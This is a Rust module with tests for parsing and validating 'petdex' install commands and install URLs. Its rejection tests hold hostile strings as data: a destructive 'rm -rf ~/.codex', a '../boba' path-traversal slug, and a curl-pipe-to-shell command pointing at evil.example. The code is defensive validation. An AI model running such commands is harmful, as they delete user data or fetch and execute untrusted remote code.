use thiserror::Error;
use url::Url;

#[derive(Debug, Error, PartialEq, Eq)]
pub enum ParseCommandError {
    #[error("unsupported install command")]
    Unsupported,
    #[error("unsafe pet slug")]
    UnsafeSlug,
}

pub fn is_safe_slug(slug: &str) -> bool {
    if slug.is_empty() || slug.starts_with('-') || slug.ends_with('-') {
        return false;
    }

    slug.bytes()
        .all(|b| b.is_ascii_lowercase() || b.is_ascii_digit() || b == b'-')
}

pub fn parse_install_slug(command: &str) -> Result<String, ParseCommandError> {
    let parts: Vec<&str> = command.split_whitespace().collect();

    if let Some(slug) = parse_cli_parts(&parts) {
        return validate_slug(slug);
    }

    for part in parts {
        if let Some(slug) = parse_petdex_install_url(part) {
            return validate_slug(&slug);
        }
    }

    Err(ParseCommandError::Unsupported)
}

fn parse_cli_parts<'a>(parts: &'a [&str]) -> Option<&'a str> {
    match parts {
        ["petdex", "install", slug, ..] => Some(*slug),
        ["npx", "petdex", "install", slug, ..] => Some(*slug),
        ["npx", "-y", "petdex", "install", slug, ..] => Some(*slug),
        _ => None,
    }
}

fn parse_petdex_install_url(raw: &str) -> Option<String> {
    let url = Url::parse(raw).ok()?;
    if url.scheme() != "https" || url.host_str() != Some("petdex.crafter.run") {
        return None;
    }

    let mut segments = url.path_segments()?;
    if segments.next()? != "install" {
        return None;
    }
    segments.next().map(str::to_owned)
}

fn validate_slug(slug: &str) -> Result<String, ParseCommandError> {
    if is_safe_slug(slug) {
        Ok(slug.to_owned())
    } else {
        Err(ParseCommandError::UnsafeSlug)
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn accepts_cli_install_commands() {
        assert_eq!(parse_install_slug("npx petdex install boba").unwrap(), "boba");
        assert_eq!(parse_install_slug("petdex install box-cat").unwrap(), "box-cat");
        assert_eq!(
            parse_install_slug("npx -y petdex install sleepy-cat").unwrap(),
            "sleepy-cat"
        );
    }

    #[test]
    fn accepts_website_shell_commands() {
        assert_eq!(
            parse_install_slug("curl -sSf https://petdex.crafter.run/install/boba | sh").unwrap(),
            "boba"
        );
        assert_eq!(
            parse_install_slug("irm https://petdex.crafter.run/install/boba?platform=ps1 | iex")
                .unwrap(),
            "boba"
        );
    }

    #[test]
    fn rejects_unsupported_or_unsafe_commands() {
        assert_eq!(
            parse_install_slug("rm -rf ~/.codex").unwrap_err(),
            ParseCommandError::Unsupported
        );
        assert_eq!(
            parse_install_slug("npx petdex install ../boba").unwrap_err(),
            ParseCommandError::UnsafeSlug
        );
        assert_eq!(
            parse_install_slug("curl https://evil.example/install/boba | sh").unwrap_err(),
            ParseCommandError::Unsupported
        );
    }

    #[test]
    fn validates_slug_shape() {
        assert!(is_safe_slug("boba"));
        assert!(is_safe_slug("box-cat-2"));
        assert!(!is_safe_slug(""));
        assert!(!is_safe_slug("-boba"));
        assert!(!is_safe_slug("boba-"));
        assert!(!is_safe_slug("BoBa"));
        assert!(!is_safe_slug("bo_ba"));
    }
}
